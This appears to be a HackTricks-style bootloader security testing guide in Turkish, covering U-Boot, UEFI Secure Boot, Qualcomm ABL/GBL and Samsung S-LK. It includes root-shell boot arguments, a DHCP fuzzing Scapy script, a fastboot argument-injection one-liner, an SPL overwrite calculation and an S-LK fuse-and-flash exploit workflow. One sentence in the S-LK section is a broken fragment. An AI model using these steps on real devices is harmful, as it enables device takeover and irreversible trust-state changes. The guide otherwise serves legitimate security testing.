# <span class="translation-source-anchor" id="bootloader-testing"></span>Önyükleyici Testi

{{#include ../../banners/hacktricks-training.md}}

Aşağıdaki adımlar, cihaz başlangıç yapılandırmalarını değiştirmek ve U-Boot ile UEFI sınıfı yükleyiciler gibi önyükleyicileri test etmek için önerilir. Erken aşamada kod çalıştırmaya, imza/geri alma korumalarını değerlendirmeye ve kurtarma ya da ağdan önyükleme yollarını kötüye kullanmaya odaklanın.

İlgili: bl2_ext yamalama yoluyla MediaTek güvenli önyükleme atlatma:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>U-Boot’ta hızlı kazanımlar ve ortam değişkenlerini kötüye kullanma

1. Yorumlayıcı kabuğuna erişin
   - Önyükleme sırasında, `bootcmd` çalışmadan önce U-Boot istemine düşmek için bilinen bir kesme tuşuna (genellikle herhangi bir tuş, 0, boşluk veya karta özgü bir "sihirli" tuş dizisi) basın.<sup>[[1]](#references)</sup>

2. Önyükleme durumunu ve değişkenleri inceleyin
   - Yararlı komutlar:
     - `printenv` (ortam değişkenlerini dökümle)
     - `bdinfo` (kart bilgileri, bellek adresleri)
     - `help bootm; help booti; help bootz` (desteklenen çekirdek önyükleme yöntemleri)
     - `help ext4load; help fatload; help tftpboot` (kullanılabilir yükleyiciler)

3. Kök kabuğu elde etmek için önyükleme bağımsız değişkenlerini değiştirin
   - Çekirdeğin normal init yerine bir kabuk açması için `init=/bin/sh` ekleyin:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. TFTP sunucunuzdan ağ üzerinden önyükleme yapın
   - Ağı yapılandırın ve yerel ağdan bir çekirdek/FIT imajı alın:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Değişiklikleri ortam değişkenleri aracılığıyla kalıcı hâle getirin
   - Ortam değişkenlerinin depolandığı alan yazmaya karşı korumalı değilse, denetimi kalıcı hâle getirebilirsiniz:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Geri dönüş yollarını etkileyen `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` gibi değişkenleri kontrol edin. Yanlış yapılandırılmış değerler, kabuğa tekrar tekrar geçiş olanağı sağlayabilir.

6. Hata ayıklama/güvenli olmayan özellikleri kontrol edin
   - Şunları arayın: `bootdelay` > 0, `autoboot` özelliğinin devre dışı olması, kısıtlanmamış `usb start; fatload usb 0:1 ...`, seri bağlantı üzerinden `loady`/`loads` yapabilme, güvenilmeyen medyadan `env import` ve imza denetimi olmadan yüklenen çekirdekler/ramdisk’ler.

7. U-Boot imajı/doğrulama testi
   - Platform FIT imajlarıyla güvenli/doğrulanmış önyükleme yaptığını iddia ediyorsa, hem imzasız hem de kurcalanmış imajları deneyin:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` yapılandırmalarının bulunmaması veya eski `verify=n` davranışı, çoğu zaman rastgele yüklerin önyüklenmesine olanak tanır.
   - Basit bir izin/verme ya da reddetme sonucuyla yetinmeyin: FIT üzerine yapılan yakın tarihli araştırmalar, doğrulama yolunun kendisinin de kimlik doğrulama öncesi bir saldırı yüzeyi olabileceğini gösterdi. Harici olarak depolanan FIT verilerini (`data-offset`, `data-position`, `data-size`), imzalı yapılandırma seçimini, `loadables` öğelerini ve overlay / `extra-conf` işleme sürecini negatif testlere tabi tutun.
   - Eşleşen bir kaynak ağacınız varsa, gerçek donanıma dokunmadan önce U-Boot sandbox'ta FIT doğrulama davranışını yeniden üretmenin hızlı bir yolu `test/vboot/vboot_test.sh` dosyasıdır.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` ve betik önyükleme akışları
   - Modern U-Boot derlemelerinde `bootcmd`, çoğu zaman Standard Boot'un etrafına sarılmış bir sarmalayıcıdan ibarettir. Bu nedenle, görünür ortam zararsız görünse bile yazılabilir ortamlar, PXE veya SPI flash gerçek güven sınırı hâline gelebilir.
   - `extlinux` bootmeth, `/` ve `/boot` altında `extlinux/extlinux.conf` dosyasını arar; betik bootmeth ise önce `boot.scr.uimg`, ardından `boot.scr` dosyasını arar. Ağ üzerinden önyüklemede betik dosyasının adı `boot_script_dhcp` üzerinden alınabilir.
   - Yararlı triyaj komutları:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Test edilecek kötüye kullanım senaryoları: `boot_targets` içinde daha önce gelen ve saldırganın kontrolündeki USB/SD ortamı, yazılabilir `/boot/extlinux/extlinux.conf`, `boot.scr` sağlayan sahte TFTP sunucusu veya `script_offset_f` üzerinden SPI destekli betik yürütme.
   - Platform FIT doğrulamasına dayanıyorsa yapılandırmaların yalnızca imaj başına değil, yapılandırma düzeyinde de imzalandığından emin olun; `required-mode=all`, gerekli anahtarlardan herhangi birini kabul etmekten daha güçlüdür.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>SPL, harici FIT verilerini doğrulama öncesinde kopyalıyor

SPL'nin FIT yüklemesinde, yapılandırma imzasının sağlam olması harici yük meta verilerini güvenli kılmaz. U-Boot, imzalı yapılandırma özelliklerinin dışında `data-position`, `data-offset` ve `data-size` değerlerini tutar. Etkilenen `load_simple_fit()` yollarında SPL, bu alanlardan kaynak ofsetini ve kopyalama uzunluğunu çıkarır, ardından görüntü karmasını denetlemeden `info->read()` **önce** çağrısını yapar. Bu nedenle yazılabilir önyükleme ortamındaki özel hazırlanmış bir FIT, imza sahteciliği yapmadan RAM'in üzerine yazabilir. İmzalı `load` özelliği normalde hedef adresi sabitler; bu nedenle ilk olarak, hedef adresten başlayarak yapılan aşırı büyük bir kopyanın yığına veya diğer denetim verilerine ulaşıp ulaşamayacağını belirleyin.<sup>[[15]](#references)[[16]](#references)</sup>

Flash okuması olduğunu varsaymak yerine kartın gerçek yükleyicisini ve bellek eşlemesini izleyin: gösterilen RAM yükleyicisi `spl_ram_load_read()` ve `memcpy()` işlevlerine ulaştı. Çağrı noktasında `fit_offset` değerini ve okuyucunun eklediği FIT taban adresini, yükleyicinin blok uzunluğunu (`spl_get_bl_len(info)`), varsa çatala özgü hizalamayı, ortaya çıkan `read_offset` değerini ve aktarım `size` değerini, hedef `src_ptr` değerini ve kaydedilmiş dönüş adresinin konumunu kaydedin. Bitişik bir eşlenmiş kaynak bölgesinin gerekli kopyalama mesafesini kapsayıp kapsamadığını, hedefle çakışıp çakışmadığını ve kaynak konumundaki baytların saldırganın kontrolündeki FIT verilerine işaret eden bir işaretçi sağlayıp sağlayamayacağını denetleyin. Tam bir işaretçi, yükleyicinin hizalama kısıtlarını karşılayamıyorsa genel [dönüş adresinin kısmi üzerine yazılması tekniği](../../binary-exploitation/stack-overflow/ret2win/) uygulanabilir.<sup>[[16]](#references)</sup>

Araştırmacıların 32 bitlik AST2600 test derlemesinde `src_ptr` değeri `0x80001000`, `memcpy` için kaydedilmiş dönüş adresi ise `0x902ffe24` konumundaydı. OpenBMC'nin yığın yerleşimi ve hizalama yardımcılarıyla değiştirilmiş bir upstream derlemesi kullandılar: RAM okuyucusu `0x10000` değerinde bir FIT tabanı ekliyordu; bu yardımcılar da kaynak ofsetini `ARCH_DMA_MINALIGN` değerine (64 bayt) aşağı yuvarlıyordu. `0x902fffe4` konumundaki kullanışlı bir little-endian işaretçi ve bir bayt eksik biten kopyalama, kaydedilmiş dönüş adresinin yalnızca en düşük üç baytını değiştirirken bilinen sıfır yüksek baytı korudu. Buna karşılık upstream RAM yükleyicisi bir baytlık blok uzunluğu kullanır; dolayısıyla bu 64 baytlık hizalama ve kısmi üzerine yazma yöntemi, SPL için genel gereklilikler değildir. Her derleme için adresleri, yükleyici blok uzunluğunu ve kopyalama kapsamını yeniden hesaplayın. Aşağıdaki özgün hesaplamada `fit_offset`, RAM okuyucusunun eklediği etkin FIT tabanını ifade eder; `load_simple_fit()` işlevine geçirilen argüman olmak zorunda değildir.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Upstream düzeltme, hem ham `data-size` değerini hem de **blok hizalı** aktarım boyutunu `info->read()` öncesinde sınırlar. Kaplama yolu gerçek arabellek kapasitesini iletirken diğer çağıranlar `CONFIG_SYS_BOOTM_LEN` kullanır; bu değer, hedefte o kadar boş bellek bulunduğunu kanıtlamaktan ziyade yalnızca gevşek bir üst sınırdır. Bir üretici çatalını değerlendirirken bu denetimlerin mevcut olduğunu doğrulayın ve izin verilen kopyalama aralığını kartın gerçek SPL yığını ve ayrılmış bölgeleriyle karşılaştırın.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Ağdan önyükleme saldırı yüzeyi (DHCP/PXE) ve kötü niyetli sunucular

9. PXE/DHCP parametrelerini bulanık test etme
   - U-Boot’un eski BOOTP/DHCP işleme kodunda bellek güvenliği sorunları görüldü. Örneğin, CVE‑2024‑42040, U-Boot belleğindeki baytları ağ üzerinden sızdırabilen özel hazırlanmış DHCP yanıtları aracılığıyla bellek ifşasını açıklar.<sup>[[4]](#references)</sup> DHCP/PXE kod yollarını aşırı uzun/uç durum değerleriyle (67 numaralı seçenek olan önyükleme dosyası adı, üretici seçenekleri, dosya/sunucu adı alanları) sınayın ve takılma/sızıntı olup olmadığını gözlemleyin.
   - Ağdan önyükleme sırasında önyükleme parametrelerini zorlamak için kısa bir Scapy örneği:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Ayrıca, PXE dosya adı alanlarının işletim sistemi tarafındaki hazırlama betiklerine zincirlendiğinde temizlenmeden kabuk/yükleyici mantığına aktarılıp aktarılmadığını doğrulayın.

10. Kötü niyetli DHCP sunucusuyla komut enjeksiyonu testi
   - Kötü niyetli bir DHCP/PXE hizmeti kurun ve önyükleme zincirinin sonraki aşamalarında komut yorumlayıcılarına ulaşmak için dosya adı veya seçenek alanlarına karakter enjekte etmeyi deneyin. Metasploit’in DHCP yardımcı modülü, `dnsmasq` veya özel Scapy betikleri işinizi görür. Önce laboratuvar ağını yalıttığınızdan emin olun.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Normal önyüklemeyi devre dışı bırakan SoC ROM kurtarma modları

Birçok SoC, flash görüntüleri geçersiz olsa bile USB/UART üzerinden kod kabul eden bir BootROM "yükleyici" modu sunar. Güvenli önyükleme sigortaları yakılmamışsa bu, zincirin çok erken bir aşamasında keyfî kod yürütme olanağı sağlayabilir.

- NXP i.MX (Seri İndirme Modu)
  - Araçlar: `uuu` (mfgtools3) veya `imx-usb-loader`.
  - Örnek: RAM’den özel bir U-Boot yükleyip çalıştırmak için `imx-usb-loader u-boot.imx`.
- Allwinner (FEL)
  - Araç: `sunxi-fel`.
  - Örnek: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` veya `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Araç: `rkdeveloptool`.
  - Örnek: Bir yükleyici hazırlamak ve özel bir U-Boot yüklemek için `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin`.

Cihazın güvenli önyükleme eFuse/OTP bitlerinin yakılıp yakılmadığını değerlendirin. Yakılmamışsa BootROM indirme modları, ilk aşama yükünüzü doğrudan SRAM/DRAM’den çalıştırarak üst düzey doğrulamaları (U-Boot, çekirdek, rootfs) sıklıkla atlar.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI/PC sınıfı önyükleyiciler: hızlı kontroller

11. ESP üzerinde kurcalama, geri alma ve anahtar kaydı testleri
   - EFI Sistem Bölümünü (ESP) bağlayın ve önyükleyici bileşenlerini kontrol edin: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, satıcı logo yolları.
   - Mümkünse işletim sisteminden Güvenli Önyükleme durumunu ve anahtar veritabanlarını dökün:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Platform Kurulum Modu'ndaysa, kimlik doğrulamasız anahtar kaydını kabul ediyorsa veya varsayılan/test Platform Anahtarıyla (PKfail sınıfı) geliyorsa, yerel yönetici ya da cihaza fiziksel erişimi olan saldırgan kendi KEK/db anahtarlarını kaydedebilir ve rastgele EFI ikili dosyalarını önyüklerken Güvenli Önyükleme “etkin” görünümünü koruyabilir.<sup>[[3]](#references)</sup>
   - Güvenli Önyükleme iptal listeleri (dbx) güncel değilse, sürümü düşürülmüş veya bilinen güvenlik açıklarına sahip imzalı önyükleme bileşenleriyle önyüklemeyi deneyin. Platform hâlâ eski shim'lere/önyükleme yöneticilerine güveniyorsa, kalıcılık sağlamak için çoğu zaman ESP'den kendi çekirdeğinizi veya `grub.cfg` dosyanızı yükleyebilirsiniz.
   - Windows'ta, `Microsoft Windows Production PCA 2011` imzalayıcısı üretici yazılımı `dbx` içinde yoksa, yamalı ana bilgisayarlar bile güvenlik açığı bulunan imzalı önyükleme yöneticilerini kabul edebilir; BlackX'te gözlemlendiği gibi.<sup>[[13]](#references)[[14]](#references)</sup> Baton Drop tarzı bir atlatma yöntemi saldırganın MOK kaydetmesini sağlayabilir; böylece meşru bir shim, sonraki önyüklemelerde bu anahtarla imzalanmış bir EFI yükünü yükleyebilir.<sup>[[12]](#references)[[13]](#references)</sup> Eski Windows imzalayıcısını sonradan iptal etmek, kayıtlı MOK'u kaldırmaz; dolayısıyla shim'e güvenilmeye devam edilirse shim tabanlı yol kalıcı olabilir.<sup>[[12]](#references)</sup>
   - Yetkili bir UEFI makinesinde bu geri alma yolunu test etmeden önce yalnızca Windows güncelleme geçmişine değil, **etkin üretici yazılımı iptal durumuna** bakın.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft, `dbx` içindeki 2011 imzalayıcısını denetlemek için salt okunur, yükseltilmiş PowerShell komutunu şöyle veriyor:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` yalnızca bir ipucudur: kurtarılabilir bir laboratuvar ortamında belirli imzalı önyükleme bileşenini ve diğer iptalleri doğrulayın.<sup>[[12]](#references)[[14]](#references)</sup> Bekleyen bir kayıt defteri güncellemesi veya süresi dolmuş bir imzalama sertifikası, tamamlanmış bir `dbx` iptaliyle aynı şey değildir.<sup>[[13]](#references)[[14]](#references)</sup>

12. Eski shim / SBAT / dbx iptal testi
   - İptaller güncel değilse, eski Microsoft imzalı shim'ler ve üretici çatalları hâlâ BYOVD tarzı bir önyükleme kiti yolu işlevi görebilir. Yalıtılmış bir laboratuvar ortamında, geçmişte güvenlik açığı bulunan bir shim'i ESP'ye yerleştirin ve kendi `grubx64.efi` dosyanızı veya çekirdeğinizi zincirleme yüklemeyi deneyin.<sup>[[11]](#references)</sup>
   - Hızlı ön değerlendirme:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Shim, iptal listesinde olmasına rağmen hâlâ çalışıyorsa üretici yazılımı/işletim sistemi güncel olmayan `dbx` güncellemelerine sahiptir ya da SBAT korumalarını üst kaynaktan hiç almamış çatallı bir yükleyiciye güveniyordur.

13. Önyükleme logosu ayrıştırma hataları (LogoFAIL sınıfı)
   - Çeşitli OEM/IBV üretici yazılımları, önyükleme logolarını işleyen DXE'deki görüntü ayrıştırma kusurlarına karşı savunmasızdı. Saldırgan ESP'ye üreticiye özgü bir yol altında hazırlanmış bir görüntü yerleştirebilir (ör. `\EFI\<vendor>\logo\*.bmp`) ve yeniden başlatabilirse, Güvenli Önyükleme etkin olsa bile erken önyükleme sırasında kod yürütülmesi mümkün olabilir. Platformun kullanıcı tarafından sağlanan logoları kabul edip etmediğini ve bu yolların işletim sisteminden yazılabilir olup olmadığını sınayın.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Android/Qualcomm ABL + GBL (Android 16) güven sınırları

Qualcomm'un ABL'sinin **Genel Önyükleyici Kitaplığı'nı (GBL)** yüklediği Android 16 cihazlarında, ABL'nin `efisp` bölümünden yüklediği UEFI uygulamasını **kimlik doğrulamasından geçirip geçirmediğini** doğrulayın. ABL yalnızca bir UEFI uygulamasının **varlığını** denetliyor ve imzaları doğrulamıyorsa, `efisp` bölümüne yazma olanağı önyükleme sırasında **işletim sistemi öncesi imzasız kod yürütme** olanağına dönüşür.<sup>[[6]](#references)[[7]](#references)</sup>

Uygulanabilir kontroller ve kötüye kullanım yolları:

- **efisp yazma ilkeli**: Özel bir UEFI uygulamasını `efisp` bölümüne yazmanın bir yoluna ihtiyacınız var (root/ayrıcalıklı hizmet, OEM uygulama hatası, kurtarma/fastboot yolu). Bu olmadan GBL yükleme açığına doğrudan erişilemez.<sup>[[6]](#references)</sup>
- **fastboot OEM argüman enjeksiyonu** (ABL hatası): Bazı derlemeler `fastboot oem set-gpu-preemption` komutunda ek belirteçleri kabul eder ve bunları çekirdek komut satırına ekler. Bu, SELinux'u izin verici moda zorlamak ve korumalı bölümlere yazmayı etkinleştirmek için kullanılabilir:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Cihaz yamalıysa komut ek argümanları reddetmelidir.<sup>[[5]](#references)[[6]](#references)</sup>
- **Kalıcı bayraklar aracılığıyla önyükleyici kilidini açma**: Bir önyükleme aşaması yükü, OEM sunucusu/onay engellerini aşarak `fastboot oem unlock` komutunu taklit etmek için kalıcı kilit açma bayraklarını (ör. `is_unlocked=1`, `is_unlocked_critical=1`) değiştirebilir. Bu, sonraki yeniden başlatmanın ardından kalıcı bir durum değişikliğidir.<sup>[[6]](#references)</sup>

Savunma/ön inceleme notları:

- ABL'nin `efisp` içindeki GBL/UEFI yükünün imzasını doğrulayıp doğrulamadığını teyit edin. Doğrulamıyorsa `efisp` bölümünü yüksek riskli bir kalıcılık alanı olarak değerlendirin.
- ABL fastboot OEM işleyicilerinin **argüman sayısını doğrulamak** ve ek belirteçleri reddetmek üzere yamalanıp yamalanmadığını izleyin.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Samsung S-LK sıkıştırılmış indirme geri çağrısı üzerine yazma ve KEY2 sigortalama

S-LK PoC, Exynos `s5e8825` ve `s5e9925` için bu yerel USB yolunu uygular; uyumluluğu belirlemek için yalnızca model adı yeterli değildir.<sup>[[17]](#references)</sup> Odin indirme protokolü üzerinden bir yükleyici aktarır, USB yanıt geri çağrısına erişilene kadar sıkıştırılmış indirme çıktısını ilerletir ve bu geri çağrıyı hazırlanan koddaki bir işaretçiyle değiştirir.<sup>[[19]](#references)</sup> Çözücüsü geri çağrıyı, arabellek düzenini, blok G/Ç yordamlarını ve yürütülebilir eşlemeyi sağlanan LK görüntüsünden türetir ve beklenmeyen düzenleri reddeder; ancak cihazın aynı görüntüyü çalıştırdığını doğrulayamaz.<sup>[[18]](#references)</sup> Sigortalanmamış bir BootROM indirme yolunun aksine, bu yaklaşım önce çalışan önyükleyicide kod yürütme elde eder, ardından güven durumunu değiştirir.<sup>[[19]](#references)[[21]](#references)</sup>

Eşleşen bir stok önyükleyici arşivi ve cihaz PIT'i ile birlikte `sign_bl.py` tarafından beklenen imzalama malzemesini kullanın.<sup>[[20]](#references)</sup> İmzalama aracı, yeniden imzalanmış çıktıları yazmadan önce BL/PIT ürün kimliğini ve bölüm boyutlarını denetler. Yeniden imzalanmış çıktılar.<sup>[[20]](#references)</sup> İmzalama iş akışını kullanmadan önce deponun Rust Android yeniden imzalayıcısını Cargo ile derleyin.<sup>[[17]](#references)</sup> Derleme betiği, yükleyicisi için önyükleyiciyi ve PIT'i paketleyerek ofset çözücüsünü çağırır; başka bir derlemenin ofsetlerini veya paketini yeniden kullanmayın.<sup>[[22]](#references)</sup> Odin modundaki telefona libusb erişimi sağlandığında, belgelenen iş akışı şöyledir:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Yükleyici, paketi ve PIT eşlemelerini doğrular, Secure Boot KEY2'yi yazıp etkinleştirmek için OTP hizmetini çağırır, ardından LK blok G/Ç yordamlarını kullanarak önyükleyici görüntülerini ve PIT'i geri okuma karma denetimleriyle flaşlar.<sup>[[21]](#references)</sup> **Sigortalama işlemi flaşlamadan önce gerçekleşir**: sonradan oluşan bir flaşlama hatası, eşleşen görüntü kümesi tamamlanmadan güven durumunu değiştirilmiş halde bırakabilir.<sup>[[21]](#references)</sup> Bunu, diğer Samsung platformlarının genel amaçlı kilit açma yöntemi olarak değil, kurtarılabilirlik açısından hassas bir önyükleme zinciri işlemi olarak değerlendirin.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Donanım uyarısı

Erken önyükleme sırasında SPI/NAND flaşla etkileşime girerken dikkatli olun (ör. okumaları atlatmak için pinleri topraklamak) ve daima flaş veri sayfasına başvurun. Yanlış zamanda yapılan kısa devreler cihaza veya programlayıcıya zarar verebilir.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Notlar ve ek ipuçları

- Ortam değişkeni verilerini RAM ile depolama arasında taşımak için `env export -t ${loadaddr}` ve `env import -t ${loadaddr}` komutlarını deneyin; bazı platformlar ortam değişkenlerinin çıkarılabilir medyadan kimlik doğrulaması olmadan içe aktarılmasına izin verir.
- `extlinux.conf` aracılığıyla önyükleme yapan Linux tabanlı sistemlerde kalıcılık sağlamak için, imza denetimi uygulanmıyorsa önyükleme bölümündeki `APPEND` satırını değiştirmek (`init=/bin/sh` veya `rd.break` eklemek) çoğu zaman yeterlidir.
- Hedef çift yuvalı / A/B güncellemeleri kullanıyorsa, önyükleyicinin dışındaki yalnızca güncelleyiciye özgü güven açıklarını gözden kaçırmamak için [ürün yazılımı analizine genel bakış](README.md) içindeki geri alma önleme ve yuva eşitleme bozulması tekniklerini inceleyin.
- Kullanıcı alanında `fw_printenv/fw_setenv` varsa, `/etc/fw_env.config` dosyasının gerçek env depolama alanıyla eşleştiğini doğrulayın. Yanlış yapılandırılmış ofsetler, yanlış MTD bölgesini okumanıza/yazmanıza neden olabilir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Ürün Yazılımı Güvenliği Testi Metodolojisi](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [LogoFAIL'in keşfi: Sistem açılışı sırasında görüntü ayrıştırmanın tehlikeleri](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: Güvenilmeyen Platform Anahtarları, UEFI ekosisteminde Güvenli Önyüklemeyi zayıflatıyor](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040 ayrıntıları](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Önceden engellendi: İki temizlenmemiş dizeyle Xiaomi'nin kilidini açmak](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite GBL açığı, saldırganların önyükleyicilerin kilidini açmasına olanak tanıyor](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Genel Önyükleyici (GBL) mimarisi](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: Güvenilmeyen girdinin kernel cmdline'a aktarılmasını düzeltme](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: set-hw-fence-value komutu için denetim ekleme](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Önyüklemeye uygun değil: U-Boot'un FIT imza doğrulamasını bozmak](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Güvenlik Açığı Notu VU#616257 - Microsoft imzalı UEFI shim önyükleyicileri Güvenli Önyükleme atlatma açığına sahip](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFI önyükleme takımı: Efsane doğrulandı](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: BlackLotus benzeri bir UEFI önyükleme takımı](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Güvenli Önyükleme değişiklikleri için Windows Önyükleme Yöneticisi iptallerini yönetme](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot yaması: Harici veriyi okumadan önce boyutunu sınırlandırma](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Gizli beneFIT'ler: U-Boot SPL'de imza doğrulamasını atlatma](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: S-LK için imzasız kod yükleme](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LK platform ofseti çözümleyicisi](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin yükleyicisi ve sigorta sürücüsü](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK önyükleyicisi ve PIT imzalama iş akışı](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK yükleyici yükü](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LK yükleyici derleme betiği](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
